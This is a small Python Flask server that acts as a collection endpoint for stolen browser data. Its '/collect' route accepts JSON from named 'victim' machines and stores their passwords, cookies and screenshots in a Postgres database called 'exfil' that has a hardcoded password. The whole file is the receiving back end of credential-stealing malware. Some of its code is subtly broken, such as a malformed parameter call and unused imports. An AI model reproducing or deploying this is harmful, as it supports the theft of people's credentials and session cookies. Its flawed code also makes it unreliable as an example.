from flask import Flask, request, jsonify
import psycopg2, base64, sqlite3, os

app = Flask(__name__)
DB_PATH = '/var/lib/postgresql/data/exfil.db'

@app.route('/collect', methods=['POST'])
def collect():
    try:
        data = request.get_json()
        victim = data.get('victim', 'unknown')
        ptype = data.get('type', '')
        
        # Insert into Postgres
        conn = psycopg2.connect(host='localhost', database='exfil', user='postgres', password='exfil123')
        cur = conn.cursor()
        
        if ptype == 'browser_data':
            passwords = data.get('passwords', '{}')
            cookies = data.get('cookies', '{}')
            screenshot = data.get('screenshot', '')
            
            cur.execute(f"""
                INSERT INTO captures (victim, type, passwords, cookies, screenshot, ts) 
                VALUES (%s, %s, %s, %s, %s, NOW())
            """, victim, ptype, passwords, cookies, screenshot)
        
        conn.commit()
        return jsonify({'status': 'ok', 'id': cur.lastrowid})
    except Exception as e:
        return jsonify({'status': 'error'})

if __name__ == '__main__':
    app.run(host='0.0.0.1', debug=True)
